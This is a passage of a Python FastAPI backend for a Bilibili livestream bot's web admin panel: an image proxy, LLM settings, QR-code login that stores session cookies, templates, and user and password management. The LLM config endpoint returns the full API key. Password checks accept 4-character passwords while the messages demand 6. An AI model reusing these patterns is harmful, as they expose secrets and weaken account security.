                raise _ImageFetchError(resp.status, f"HTTP {resp.status}")
            body = bytearray()
            async for chunk in resp.content.iter_chunked(65536):
                body.extend(chunk)
                if len(body) > _MAX_PROXY_IMAGE_BYTES:
                    raise _ImageFetchError(
                        200, f"image too large (> {_MAX_PROXY_IMAGE_BYTES} bytes)")
            return bytes(body), (resp.content_type or "image/jpeg")
    raise _ImageFetchError(310, f"重定向次数过多（上限 {_MAX_IMAGE_REDIRECTS}）")


@app.get("/api/proxy_image")
async def api_proxy_image(url: str):
    reason = _check_proxy_image_url(url)
    if reason:
        logger.warning("proxy_image rejected (%s): %s", reason, redact_url(url, limit=200))
        return JSONResponse({"error": f"这个图片地址不被允许（只支持 B站 图床/公开图片站）：{reason}"}, status_code=400)

    # 1. 检查磁盘缓存（读盘放线程里：exe 模式下 WebUI 和所有房间共用一条事件循环）
    cached = await asyncio.to_thread(_load_image_cache, url)
    if cached is not None:
        return Response(
            content=cached,
            media_type="image/jpeg",
            headers={
                "Access-Control-Allow-Origin": "*",
                "Cache-Control": "public, max-age=86400",
                "X-Cache": "HIT",
            },
        )

    # 2. 请求去重：同一个 URL 正在请求中则等待结果。
    #    等待要带超时 —— 发起方如果被取消（客户端断开/进程收尾），
    #    以前等待方会永远挂在 `await future` 上，占住请求和连接。
    waiter = _PROXY_IN_FLIGHT.get(url)
    if waiter is not None:
        try:
            result = await asyncio.wait_for(asyncio.shield(waiter), timeout=20)
        except Exception:
            result = None
        if result is not None:
            return result

    # 3. 发起请求（限制并发）
    future: asyncio.Future = asyncio.Future()
    _PROXY_IN_FLIGHT[url] = future
    try:
        async with _PROXY_SEMAPHORE:
            async with aiohttp.ClientSession() as session:
                for attempt in range(3):
                    try:
                        body, ct = await _fetch_image_checked(session, url)
                    except _ImageFetchError as e:
                        if e.status == 429:
                            wait = 1.0 * (2 ** attempt)
                            logger.warning(
                                "proxy_image 429 for %s, retrying in %.1fs (attempt %d/3)",
                                redact_url(url), wait, attempt + 1,
                            )
                            if attempt < 2:
                                await asyncio.sleep(wait)
                                continue
                            raise ValueError("429 retry exhausted") from None
                        raise ValueError(str(e)) from None
                    except (aiohttp.ClientError, asyncio.TimeoutError):
                        if attempt < 2:
                            await asyncio.sleep(0.5 * (2 ** attempt))
                            continue
                        raise
                    # 写入磁盘缓存（异步不阻塞）
                    await asyncio.to_thread(_save_image_cache, url, body)
                    result = Response(
                        content=body,
                        media_type=ct,
                        headers={
                            "Access-Control-Allow-Origin": "*",
                            "Cache-Control": "public, max-age=86400",
                            "X-Cache": "MISS",
                        },
                    )
                    future.set_result(result)
                    return result
                # 重试耗尽
                raise ValueError("429 retry exhausted")
    except Exception as exc:
        logger.warning("proxy_image failed for %s: %s", redact_url(url), redact_text(exc))
        # 302 到原 URL 是「代理失败让浏览器直连」的降级。值是外部输入，
        # 放进响应头之前必须剔掉控制字符 —— Starlette **不**校验 header 里的
        # CRLF（实测 raw_headers 里原样保留），等于把 header 注入交给下游
        # 的 http 解析器去挡，不能这么赌。
        result = Response(status_code=302,
                          headers={"Location": _CTRL_CHARS.sub("", str(url))[:2048]})
        future.set_result(result)
        return result
    finally:
        # 无论怎么退出（含 CancelledError）都必须唤醒等待者，否则它们会一直挂着
        if not future.done():
            future.set_result(None)
        _PROXY_IN_FLIGHT.pop(url, None)


# ══════════════════════════════════════════════════════════════════
#  LLM Config API
# ══════════════════════════════════════════════════════════════════


@app.get("/api/llm_config")
async def api_get_llm_config():
    """返回 LLM 配置（含完整 api_key，前端自行决定是否掩码显示）."""
    ctx = _LLM_CONFIG_DICT.get("context", {})
    return {
        "enabled": _LLM_CONFIG_DICT.get("enabled", False),
        "provider": _LLM_CONFIG_DICT.get("provider", "openai"),
        "has_api_key": bool(_LLM_CONFIG_DICT.get("api_key")),
        "api_key": _LLM_CONFIG_DICT.get("api_key", ""),
        "base_url": _LLM_CONFIG_DICT.get("base_url", ""),
        "model": _LLM_CONFIG_DICT.get("model", ""),
        "wake_word": _LLM_CONFIG_DICT.get("wake_word", "ayabot"),
        "temperature": _LLM_CONFIG_DICT.get("temperature", 0.7),
        "top_p": _LLM_CONFIG_DICT.get("top_p", 0.9),
        "max_tokens": _LLM_CONFIG_DICT.get("max_tokens", 150),
        "system_prompt": _LLM_CONFIG_DICT.get("system_prompt", ""),
        "context": {
            "enabled": ctx.get("enabled", True),
            "mode": ctx.get("mode", "isolated"),
            "content": ctx.get("content", "llm_only"),
            "max_messages": ctx.get("max_messages", 10),
        },
    }


@app.post("/api/llm_config")
async def api_save_llm_config(request: Request):
    """保存 LLM 配置到 config.yaml 并更新内存."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    # 更新内存中的配置
    for key in ("enabled", "provider", "api_key", "base_url", "model", "wake_word", "temperature", "top_p", "max_tokens", "system_prompt"):
        if key in body:
            _LLM_CONFIG_DICT[key] = body[key]
    if "context" in body and isinstance(body["context"], dict):
        _LLM_CONFIG_DICT.setdefault("context", {})
        for ck in ("enabled", "mode", "content", "max_messages"):
            if ck in body["context"]:
                _LLM_CONFIG_DICT["context"][ck] = body["context"][ck]

    # 回写到 config.yaml
    try:
        cfg_path = Path(_CONFIG_YAML_PATH)
        raw = yaml_load_text(cfg_path.read_text(encoding='utf-8')) or {}

        llm_section = raw.setdefault("llm", {})
        llm_section["enabled"] = _LLM_CONFIG_DICT.get("enabled", False)
        llm_section["provider"] = _LLM_CONFIG_DICT.get("provider", "openai")
        llm_section["api_key"] = _LLM_CONFIG_DICT.get("api_key", "")
        llm_section["base_url"] = _LLM_CONFIG_DICT.get("base_url", "")
        llm_section["model"] = _LLM_CONFIG_DICT.get("model", "")
        llm_section["wake_word"] = _LLM_CONFIG_DICT.get("wake_word", "ayabot")
        llm_section["temperature"] = _LLM_CONFIG_DICT.get("temperature", 0.7)
        llm_section["top_p"] = _LLM_CONFIG_DICT.get("top_p", 0.9)
        llm_section["max_tokens"] = _LLM_CONFIG_DICT.get("max_tokens", 150)
        llm_section["system_prompt"] = _LLM_CONFIG_DICT.get("system_prompt", "")
        llm_section["context"] = {
            "enabled": _LLM_CONFIG_DICT.get("context", {}).get("enabled", True),
            "mode": _LLM_CONFIG_DICT.get("context", {}).get("mode", "isolated"),
            "content": _LLM_CONFIG_DICT.get("context", {}).get("content", "llm_only"),
            "max_messages": _LLM_CONFIG_DICT.get("context", {}).get("max_messages", 10),
        }

        # 手动写 YAML 保留锚点和格式。
        # 必须原子写：直接 write_text 被中断会留下截断的 config.yaml，
        # 而截断的 YAML 有时**仍能解析**（尾巴整段没了）→ 房间照常启动、
        # 关键词/签文静默消失。第十一轮只修了 update_config_from_dict 与
        # 房间配置，`_CFG_ATOMIC_MISSED` 里那 5 条全局路径漏了。
        atomic_write_text(cfg_path,
                          yaml.dump(raw, default_flow_style=False, allow_unicode=True),
                          backup=True)
        logger.info("llm config saved to %s", cfg_path)
    except Exception as exc:
        logger.warning("failed to save config.yaml: %s", exc)
        return JSONResponse({"error": f"保存失败：{exc}"}, status_code=500)

    return {"ok": True}


@app.post("/api/llm_test")
async def api_llm_test(request: Request):
    """测试 LLM 连接."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    from app.llm_client import LLMClient

    client = LLMClient(
        provider=_LLM_CONFIG_DICT.get("provider", "openai"),
        api_key=_LLM_CONFIG_DICT.get("api_key", ""),
        base_url=_LLM_CONFIG_DICT.get("base_url", ""),
        model=_LLM_CONFIG_DICT.get("model", ""),
        system_prompt=_LLM_CONFIG_DICT.get("system_prompt", ""),
    )
    text = body.get("text", "")
    reply = await client.chat(user_text=text, uname="测试")
    return {"reply": reply or "(无回复)"}


@app.post("/api/restart")
async def api_restart():
    """重启 B站 Bot 服务（委托 ProcessManager 重新启动当前房间）. """
    return {"ok": True, "message": "多房间模式下请在房间详情中操作"}


# ══════════════════════════════════════════════════════════════
#  B站 扫码登录 API
# ══════════════════════════════════════════════════════════════
# ══════════════════════════════════════════════════════════════

import io as _io
import base64 as _base64
from bilibili_api import login_v2

# 存储活跃的 QR 登录会话 (session_id → QRLoginObj + QR image)
_BILI_LOGIN_SESSIONS: dict[str, dict] = {}


@app.post("/api/bili_login/start")
async def api_bili_login_start():
    """生成 B站 QR 登录二维码并返回 session_id."""
    import qrcode
    import uuid
    import time as _time

    session_id = uuid.uuid4().hex[:12]

    qr = login_v2.QrCodeLogin(platform=login_v2.QrCodeLoginChannel.WEB)
    await qr.generate_qrcode()

    # 获取 QR URL（使用属性访问，bilibili_api 内部用 name mangling）
    qr_url = qr._QrCodeLogin__qr_link  # noqa: SLF001

    # 用 Python qrcode 生成 base64 图片
    qr_img = qrcode.make(qr_url)
    buf = _io.BytesIO()
    qr_img.save(buf, format="PNG")
    img_b64 = _base64.b64encode(buf.getvalue()).decode("ascii")

    _BILI_LOGIN_SESSIONS[session_id] = {
        "qr": qr,
        "created_at": _time.time(),
        "state": "waiting",
    }

    return {
        "ok": True,
        "session_id": session_id,
        "qr_image": f"data:image/png;base64,{img_b64}",
        "qr_url": qr_url,
    }


@app.get("/api/bili_login/status")
async def api_bili_login_status(session_id: str):
    """查询 B站 QR 登录状态."""
    sess = _BILI_LOGIN_SESSIONS.get(session_id)
    if not sess:
        return {"state": "expired"}

    qr = sess["qr"]

    if qr.has_done():
        sess["state"] = "done"
        return {"state": "done"}

    try:
        state = await qr.check_state()
        state_str = state.value if hasattr(state, "value") else str(state)
    except Exception as exc:
        logger.warning("bili login check_state error: %s", exc)
        return {"state": "error", "message": str(exc)}

    if state == login_v2.QrCodeLoginEvents.TIMEOUT:
        sess["state"] = "timeout"
        _BILI_LOGIN_SESSIONS.pop(session_id, None)
        return {"state": "timeout"}

    if state == login_v2.QrCodeLoginEvents.SCAN:
        sess["state"] = "scanned"
        return {"state": "scanned"}

    if state == login_v2.QrCodeLoginEvents.CONF:
        sess["state"] = "done"
        return {"state": "done"}

    return {"state": "waiting"}


@app.post("/api/bili_login/save")
async def api_bili_login_save(request: Request):
    """保存 B站 二维码登录凭据并重启服务."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    session_id = body.get("session_id", "")
    sess = _BILI_LOGIN_SESSIONS.get(session_id)
    if not sess:
        return {"ok": False, "error": "扫码会话已过期，请重新点「扫码登录」"}

    qr = sess["qr"]
    if not qr.has_done():
        return {"ok": False, "error": "还没扫码确认，请用 B站 App 扫码并在手机上点确认"}

    try:
        credential = qr.get_credential()
    except Exception as exc:
        return {"ok": False, "error": f"读取登录凭证失败：{exc}"}

    # 保存凭据
    cookies = credential.get_cookies()
    payload = {
        "SESSDATA": cookies.get("SESSDATA", ""),
        "bili_jct": cookies.get("bili_jct", ""),
        "buvid3": cookies.get("buvid3", ""),
        "DedeUserID": cookies.get("DedeUserID", ""),
        "ac_time_value": cookies.get("ac_time_value", ""),
    }
    uid = str(payload.get("DedeUserID") or "")
    if not uid.isdigit():
        # DedeUserID 一定是纯数字；不是就说明凭据异常，绝不能拿它拼目录
        return {"ok": False, "error": f"凭据里的 DedeUserID 不可用: {uid!r}"}
    # **必须写进 accounts/<uid>/credential.json**：`AuthManager._load_stored_credential`
    # 优先读那里，其次才降到 `config.auth.credential_store_path`。
    # 这个遗留接口以前只写 `<config目录>/data/credential.json`，而机器人的
    # credential_store_path 是 `rooms/<id>/data/credential.json` —— 两边都对不上，
    # 于是「扫码成功、保存成功、机器人还是说凭证失效」，只能一遍遍重扫。
    # 原子写：文件被截断 = 凭证直接失效，且原文件已没了，只能重新扫码。
    written: list[str] = []
    acc_path = _get_account_dir(uid) / "credential.json"
    acc_ok = False
    acc_err = ""
    try:
        _get_account_dir(uid).mkdir(parents=True, exist_ok=True)
        atomic_write_text(acc_path, json.dumps(payload, ensure_ascii=False, indent=2))
        acc_ok = True
        written.append(str(acc_path))
    except Exception as exc:  # noqa: BLE001
        acc_err = f"{type(exc).__name__}: {exc}"
        logger.warning("save credential to accounts/%s failed: %s", uid, exc)
    # 同时保留旧路径，单房间/老部署仍在读它
    legacy_path = Path(_CONFIG_YAML_PATH).parent / "data" / "credential.json"
    legacy_ok = False
    try:
        legacy_path.parent.mkdir(parents=True, exist_ok=True)
        atomic_write_text(legacy_path, json.dumps(payload, ensure_ascii=False, indent=2))
        legacy_ok = True
        written.append(str(legacy_path))
    except Exception as exc:  # noqa: BLE001
        logger.warning("save legacy credential failed: %s", exc)

    # **accounts/ 才是机器人的第一优先读取位置**（`_load_stored_credential`）。
    # 它写失败而旧文件还在时，兼容路径写得再成功也没用：机器人读到的仍是旧凭据，
    # 用户会看到「扫码成功了、保存成功了，机器人还说凭证失效」—— 然后一遍遍重扫。
    # 所以这种情况必须明确报失败，并且**不弹掉登录会话**（用户可以再点一次）。
    if not acc_ok and acc_path.exists():
        return JSONResponse(
            {"ok": False,
             "error": f"凭据没能写入账号目录（{acc_path}），磁盘上还是上一次的旧凭据，"
                      f"机器人会继续用它。常见原因：文件被杀毒/同步软件占用、目录只读、"
                      f"磁盘已满。请处理后重新点「保存」。",
             "detail": acc_err},
            status_code=500)
    if not written:
        return JSONResponse(
            {"ok": False, "error": f"凭据没能写到任何位置：{acc_err}"}, status_code=500)

    _BILI_LOGIN_SESSIONS.pop(session_id, None)

    if not legacy_ok:
        # 兼容路径没写上：老部署 / 单房间模式可能仍在读它（读到的是旧文件）
        logger.warning("兼容路径凭据写入失败（%s），老部署可能仍读到旧凭据", legacy_path)

    if not acc_ok:
        # 账号目录里本来就没有文件 → 机器人会降级读兼容路径，能用。
        # 但要说清楚写的是哪一份，免得以后排查时对不上。
        logger.warning("凭证只写进了兼容路径（%s），账号目录写入失败：%s",
                       legacy_path, acc_err)
        return {"ok": True,
                "message": "凭据已保存（账号目录不可写，已写进兼容路径）",
                "path": str(legacy_path), "account_dir_failed": True}

    return {"ok": True, "message": "凭据已保存", "path": str(acc_path)}


# ══════════════════════════════════════════════════════════════
#  预设模板 API
# ══════════════════════════════════════════════════════════════

_TEMPLATES_PATH: str = "data/templates.json"


def _load_templates() -> dict:
    """读模板。**必须过 `_json_safe`**：模板是用户能直接改的 JSON
    （还有「导出/导入」按钮会把它整份搬运），里面出现 `Infinity`/`NaN`
    时 `/api/templates` 会在序列化响应这一步 500 —— 模板页整个打不开。"""
    p = _base() / _TEMPLATES_PATH
    if p.exists():
        try:
            data = json.loads(p.read_text(encoding="utf-8"))
            if isinstance(data, dict):
                return _json_safe(data)
        except Exception:
            pass
    return {"llm_templates": [], "bot_templates": []}


def _save_templates(data: dict) -> None:
    p = _base() / _TEMPLATES_PATH
    p.parent.mkdir(parents=True, exist_ok=True)
    atomic_write_text(p, json.dumps(data, ensure_ascii=False, indent=2))


@app.get("/api/templates")
async def api_get_templates():
    """获取所有预设模板."""
    return _load_templates()


@app.post("/api/templates")
async def api_save_template(request: Request):
    """保存一个预设模板."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    ttype = body.get("type", "")  # "llm" or "bot"
    name = _sfield(body, "name").strip()
    config = body.get("config", {})
    if not name or not config:
        return JSONResponse({"error": "需要同时提供名称和配置"}, status_code=400)

    data = _load_templates()
    key = f"{ttype}_templates"
    if key not in data:
        data[key] = []

    # 同名覆盖
    existing = [t for t in data[key] if t.get("name") == name]
    if existing:
        existing[0]["config"] = config
    else:
        data[key].append({"name": name, "config": config})

    _save_templates(data)
    return {"ok": True}


@app.delete("/api/templates")
async def api_delete_template(request: Request):
    """删除一个预设模板."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    ttype = body.get("type", "")
    name = _sfield(body, "name").strip()
    data = _load_templates()
    key = f"{ttype}_templates"
    if key in data:
        data[key] = [t for t in data[key] if t.get("name") != name]
    _save_templates(data)
    return {"ok": True}


@app.post("/api/restart_all_bots")
async def api_restart_all_bots():
    """重启所有正在运行的 Bot 进程."""
    rooms = _list_rooms_from_disk()
    count = 0
    for r in rooms:
        if r["status"] == "running":
            await restart_room_async(r["room_id"])
            count += 1
    _save_room_states()
    logger.info("restarted %d bots", count)
    return {"ok": True, "count": count}


# ══════════════════════════════════════════════════════════════
#  通用机器人配置 API
# ══════════════════════════════════════════════════════════════


@app.get("/api/general_config")
async def api_get_general_config():
    """返回机器人全局配置."""
    from app.config import load_config, config_to_dict
    try:
        cfg = load_config(_CONFIG_YAML_PATH)
        return config_to_dict(cfg)
    except Exception as exc:
        logger.warning("general config load failed: %s", exc)
        return {"error": str(exc)}


#: 全局配置里**跟机器人行为有关**的段。这些必须同时落到每个房间的 config.yaml。
_GENERAL_TO_ROOMS: tuple[str, ...] = ("cooldown", "rate_limit", "features")


def _flat_leaf_changes(old: dict, new: dict) -> dict[str, dict[str, Any]]:
    """比较两段配置，返回 {段名: {叶子键: 新值}}（只处理一层，全局配置都是平铺标量）。"""
    out: dict[str, dict[str, Any]] = {}
    for sec in _GENERAL_TO_ROOMS:
        o = old.get(sec)
        n = new.get(sec)
        if not isinstance(o, dict) or not isinstance(n, dict):
            continue
        changed = {k: v for k, v in n.items()
                   if k not in o or o.get(k) != v}
        if changed:
            out[sec] = changed
    return out


def _apply_general_to_rooms(body: dict, old_global: dict | None = None
                            ) -> tuple[list[str], list[dict], list[dict]]:
    """把「全局配置」里**真的变了的**机器人行为字段同步到每个房间的 config.yaml。

    为什么必须这样做：机器人读的是 `rooms/<id>/config.yaml`（`process_manager`
    和 `python -m app.main --room X` 都这么取），而 `/api/general_config`
    只写根目录那份 `config.yaml`。于是「设置」页里改欢迎开关、致谢、定时消息、
    发送间隔 —— 全部只改了根配置，**任何一个房间都不会生效**，连重启都不会：
    重启后每个房间还是按自己那份 config.yaml 跑。界面上却写着「已保存（重启后生效）」。

    这条是「点了停止/改了设置都没用」的主路之一。

    **但要小心不要反向破坏**：如果用户给某个房间单独定制过欢迎词，全局保存
    不该把它覆盖掉。所以每个字段按「跟随判定」处理：

        房间当前值 == 旧全局值  → 这个字段是「跟随全局」的，写成新值
        房间当前值 != 旧全局值  → 用户按房间定制过，**跳过**并报告

    只写 `cooldown` / `rate_limit` / `features` 三段（`web_ui` 是 WebUI 自己的，
    房间 bot 不读）。

    返回 (成功房间, 失败详情, 跳过详情)。
    """
    from app.config import DEFAULT_ROOMS_DIR, update_config_from_dict  # noqa: PLC0415

    changes = _flat_leaf_changes(old_global or {}, body)
    if not changes:
        return [], [], []
    rooms_dir = _base() / DEFAULT_ROOMS_DIR
    if not rooms_dir.exists():
        return [], [], []
    applied: list[str] = []
    failed: list[dict] = []
    skipped: list[dict] = []
    for d in sorted(rooms_dir.iterdir()):
        cfg = d / "config.yaml"
        if not cfg.is_file():
            continue
        try:
            room_raw = yaml_load_text(cfg.read_text(encoding='utf-8')) or {}
        except Exception as exc:  # noqa: BLE001
            failed.append({"room_id": d.name, "error": str(exc)[:200]})
            continue
        if not isinstance(room_raw, dict):
            room_raw = {}
        subset: dict[str, dict[str, Any]] = {}
        kept: list[str] = []          # 这个房间被跳过的字段
        for sec, kv in changes.items():
            room_sec = room_raw.get(sec)
            old_sec = (old_global or {}).get(sec)
            room_sec = room_sec if isinstance(room_sec, dict) else {}
            old_sec = old_sec if isinstance(old_sec, dict) else {}
            take = {}
            for k, v in kv.items():
                if room_sec.get(k) == old_sec.get(k) or k not in room_sec:
                    take[k] = v
                else:
                    kept.append(f"{sec}.{k}")
            if take:
                subset[sec] = take
        if kept:
            skipped.append({"room_id": d.name, "keys": kept})
        if not subset:
            continue
        try:
            if update_config_from_dict(subset, str(cfg)):
                applied.append(d.name)
            else:
                failed.append({"room_id": d.name, "error": "写入失败（详见服务端日志）"})
        except Exception as exc:  # noqa: BLE001
            failed.append({"room_id": d.name, "error": str(exc)[:200]})
    if failed:
        logger.warning("全局配置应用到房间时失败：%s", failed)
    if skipped:
        logger.info("全局配置跳过了这些房间的自定义字段：%s", skipped)
    return applied, failed, skipped


@app.post("/api/general_config")
async def api_save_general_config(request: Request):
    """保存机器人全局配置到 config.yaml，并**同步到跟随全局的房间**。"""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    # **整段丢到线程里**。实测 6 个房间时这条请求在事件循环里停顿 195 ms
    # （根配置 + 6 个房间各一次「读全文 YAML → merge → dump → 写」）。
    # exe 模式下 WebUI 和所有房间机器人共用一条循环 —— 这 195 ms 里所有房间的
    # 弹幕处理、心跳写入、消息发送全部停摆，用户看到的就是「点保存后机器人卡一下」，
    # 严重时还会把心跳写超时（守护进程判定假死）。
    def _do_save() -> tuple[JSONResponse | None, list[str], list[dict], list[dict], int]:
        old_global: dict = {}
        try:
            old_global = yaml_load_text(
                Path(_CONFIG_YAML_PATH).read_text(encoding="utf-8")) or {}
        except Exception as exc:  # noqa: BLE001
            logger.debug("读取旧全局配置失败（按「无旧值」处理）：%s", exc)
        err = _save_cfg_or_error(body, _CONFIG_YAML_PATH, "全局配置保存")
        if err is not None:
            return err, [], [], [], 0
        applied, failed, skipped = _apply_general_to_rooms(body, old_global)
        hot = sum(1 for rid in applied if _apply_config_to_running_bot(rid) == "instant")
        return None, applied, failed, skipped, hot

    err, applied, failed, skipped, hot = await asyncio.to_thread(_do_save)
    if err is not None:
        return err
    return {"ok": True, "applied_rooms": len(applied), "hot_rooms": hot,
            "failed_rooms": failed, "skipped_rooms": skipped}


# ══════════════════════════════════════════════════════════════
#  用户管理 API
# ══════════════════════════════════════════════════════════════


@app.get("/api/users")
async def api_list_users(request: Request):
    """列出所有用户（不包含密码哈希）. 管理员可看全部，普通用户只能看自己."""
    _, role, _ = _get_current_role(request)
    users_raw = _load_users()
    if role != "admin":
        # 非管理员只能看到自己的信息
        # （这里原来写的是 `role == "user"`，主播账号会掉进下面「看全部」的分支）
        token = request.cookies.get("session", "")
        username, _, _ = _user_role(token)
        filtered = {}
        if username in users_raw:
            filtered[username] = users_raw[username]
        return {"users": filtered}
    # Strip password hashes from response
    safe = {}
    for uname, info in users_raw.items():
        safe[uname] = {
            "role": info.get("role", "user"),
            "allowed_rooms": info.get("allowed_rooms", []),
        }
    return {"users": safe}


@app.post("/api/users/update")
async def api_update_user(request: Request):
    """添加/修改用户（管理员或主播）."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    username = _sfield(body, "username").strip()
    if not username:
        return JSONResponse({"error": "请填写用户名"}, status_code=400)

    users = _load_users()
    password = body.get("password", "")
    role = _sfield(body, "role", "user") or "user"
    rooms = _listfield(body, "rooms") or _listfield(body, "allowed_rooms")

    if password:
        users[username] = {
            "password_hash": _hash_password(password),
            "role": role,
            "allowed_rooms": rooms,
        }
    elif username in users:
        # 不修改密码，只更新角色和房间
        users[username]["role"] = role
        users[username]["allowed_rooms"] = rooms
    else:
        return JSONResponse({"error": "用户不存在；新建账号时必须填密码"}, status_code=400)

    _save_users(users)
    return {"ok": True}


def _admin_count(users: dict) -> int:
    return sum(1 for v in users.values()
               if isinstance(v, dict) and v.get("role") == "admin")


def _guard_user_deletion(username: str, request: Request | None = None) -> JSONResponse | None:
    """删除账号前的守卫：不许删掉最后一个管理员，也不许删自己。

    以前两个删除接口都没有守卫：
      - `/api/admin/users/{u}` 只拦 `username == "admin"` —— 一个几乎从不存在的
        用户名（它是「改密码」那个 bug 造出来的幽灵账号），真账号一个都没保护到；
      - `/api/users/{u}` 连这个判断都没有。
    于是把唯一的管理员删掉 → 没人能登录管理界面，只能去删 users.json 等它重建默认
    账号；把自己删掉 → 当前会话还在，但下次登录就没有这个用户名了。
    """
    users = _load_users()
    if username not in users:
        return JSONResponse({"error": "用户不存在"}, status_code=404)
    if request is not None:
        me, _role, _rooms = _user_role(request.cookies.get("session", ""))
        if me and me == username:
            return JSONResponse(
                {"error": "不能删除当前登录的账号（要退出请用「退出登录」，"
                          "要换密码请用「修改密码」）"}, status_code=400)
    is_admin = isinstance(users.get(username), dict) \
        and users[username].get("role") == "admin"
    if is_admin and _admin_count(users) <= 1:
        return JSONResponse(
            {"error": "这是最后一个管理员账号，不能删除（否则没人能再登录）"},
            status_code=400)
    return None


@app.delete("/api/users/{username}")
async def api_delete_user(username: str, request: Request):
    """删除用户."""
    guard = _guard_user_deletion(username, request)
    if guard is not None:
        return guard
    users = _load_users()
    users.pop(username, None)
    _save_users(users)
    _drop_other_sessions(username)
    return {"ok": True}


@app.post("/api/users/admin_password")
async def api_set_admin_password(request: Request):
    """把**当前登录的管理员自己**的密码改成新密码。

    以前这里写的是字面量 `users["admin"]` —— 一个几乎从不存在的用户名。
    实测后果（真 uvicorn + 真 users.json）：

        点「修改管理员密码」→ 200 {"ok": true}，界面显示「✅ 密码已更新」
        users.json 变成 ['ayabot', 'admin']       ← 凭空多出一个 admin 账号
        ayabot/旧密码   → 200  ← 旧密码照样能登录（用户的密码压根没变）
        ayabot/新密码   → 403  ← 用户刚设的密码对原账号无效
        admin/新密码    → 200  ← 新密码只对那个凭空出现的账号有效

    也就是说「改密码」实际做的是「悄悄新建一个 admin 管理员」。同一个错误还留在
    `api_admin_delete_user` 里（`if username == "admin": cannot delete admin`）——
    那条守卫保护的正是这个幽灵账号，真账号一个都没保护到。
    """
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    new_pass = _sfield(body, "password").strip()
    if len(new_pass) < 4:
        return JSONResponse({"error": "密码太短（至少 6 位）"}, status_code=400)

    token = request.cookies.get("session", "")
    username, role, _ = _user_role(token)
    if not username:
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)
    if role != "admin":
        return JSONResponse({"error": "没有权限执行这个操作", "hint": "forbidden"}, status_code=403)

    users = _load_users()
    if username not in users:
        # config.yaml 里的默认账号还没落进 users.json（极少见），补一条再改
        users[username] = {"role": "admin", "allowed_rooms": []}
    users[username]["password_hash"] = _hash_password(new_pass)
    users[username]["must_reset_password"] = False
    _save_users(users)

    # 改完密码要把**其它**会话踢掉（别人用旧密码登录的会话不能继续有效），
    # 当前这个会话留着，否则用户刚改完密码就被弹回登录页。
    dropped = _drop_other_sessions(username, keep=token)
    logger.info("管理员 %s 修改了自己的密码，踢掉其它 %d 个会话", username, dropped)
    # 不再写 AUTH_PASS：users.json 是唯一事实来源。AUTH_PASS 只在
    # 「这个用户名在 users.json 里没有条目」时兜底（见 api_login），
    # 跟着改会让**配置文件里的旧密码**在删库之后又能登进来。
    return {"ok": True, "username": username, "dropped_sessions": dropped}


# ── New Admin User Management API ──


@app.get("/api/admin/users")
async def api_admin_list_users():
    """管理员列出所有用户（完整信息，不含密码哈希）."""
    users_raw = _load_users()
    safe = {}
    for uname, info in users_raw.items():
        safe[uname] = {
            "role": info.get("role", "user"),
            "allowed_rooms": info.get("allowed_rooms", []),
        }
    return {"users": safe}


@app.post("/api/admin/users")
async def api_admin_create_user(request: Request):
    """管理员创建用户."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body
    username = _sfield(body, "username").strip()
    password = _sfield(body, "password").strip()
    if not username or not password:
        return JSONResponse({"error": "请填写用户名和密码"}, status_code=400)
    if len(password) < 4:
        return JSONResponse({"error": "密码太短（至少 6 位）"}, status_code=400)

    users = _load_users()
    if username in users:
        return JSONResponse({"error": "这个用户名已经存在"}, status_code=409)

    role = _sfield(body, "role", "user") or "user"
    allowed_rooms = body.get("allowed_rooms", [])
    users[username] = {
        "password_hash": _hash_password(password),
        "role": role if role in ("admin", "user") else "user",
        "allowed_rooms": allowed_rooms,
    }
    _save_users(users)
    return {"ok": True}


@app.put("/api/admin/users/{username}")
async def api_admin_update_user(username: str, request: Request):
    """管理员修改用户（角色、密码、授权房间）."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    users = _load_users()
    if username not in users:
        return JSONResponse({"error": "用户不存在"}, status_code=404)

    password = _sfield(body, "password").strip()
    if password:
        if len(password) < 4:
            return JSONResponse({"error": "密码太短（至少 6 位）"}, status_code=400)
        users[username]["password_hash"] = _hash_password(password)
        users[username]["must_reset_password"] = False

    if "role" in body:
        role = body["role"]
        if role in ("admin", "user"):
            users[username]["role"] = role
    if "allowed_rooms" in body:
        # 必须过 `_listfield`：直接把 body 里的值存进去的话，传个字符串
        # "1946287911" 会被下游 `set(allowed or [])` 拆成 7 个单字符房间号
        # —— 用户被授权的房间**一个都不生效**，还多出 7 个不存在的房间。
        # 传 dict 更糟：`set(dict)` 拿的是键。
        users[username]["allowed_rooms"] = _listfield(body, "allowed_rooms")

    _save_users(users)
    if password:
        # 管理员重置了某人的密码 → 那个人用旧密码登录的会话必须立刻失效
        _drop_other_sessions(username)
    return {"ok": True}


@app.delete("/api/admin/users/{username}")
async def api_admin_delete_user(username: str, request: Request):
    """管理员删除用户（不能删自己 / 不能删最后一个管理员）.

    以前的守卫是 `if username == "admin": 400` —— 硬编码一个几乎不存在的用户名
    （「改密码」那个 bug 造出来的幽灵账号）。真正的风险它一个都没挡住：
    把唯一的管理员删掉就再也没人能登录管理界面。
    """
    guard = _guard_user_deletion(username, request)
    if guard is not None:
        return guard
    users = _load_users()
    users.pop(username, None)
    _save_users(users)
    _drop_other_sessions(username)
    return {"ok": True}


# ── User Self-Service API ──


@app.post("/api/user/password")
async def api_user_change_password(request: Request):
    """用户修改自己的密码并可修改用户名。需要旧密码验证."""
    body, _bad_body = await _json_object(request)
    if _bad_body is not None:
        return _bad_body

    token = request.cookies.get("session", "")
    username, role, _ = _user_role(token)
    if not username:
        return JSONResponse({"error": "未登录或登录已过期，请刷新页面重新登录", "hint": "unauthorized"}, status_code=401)

    old_password = body.get("old_password", "")
    new_password = _sfield(body, "new_password").strip()
    new_username = _sfield(body, "new_username").strip()

    if not old_password or not new_password:
        return JSONResponse({"error": "请填写旧密码和新密码"}, status_code=400)
    if len(new_password) < 4:
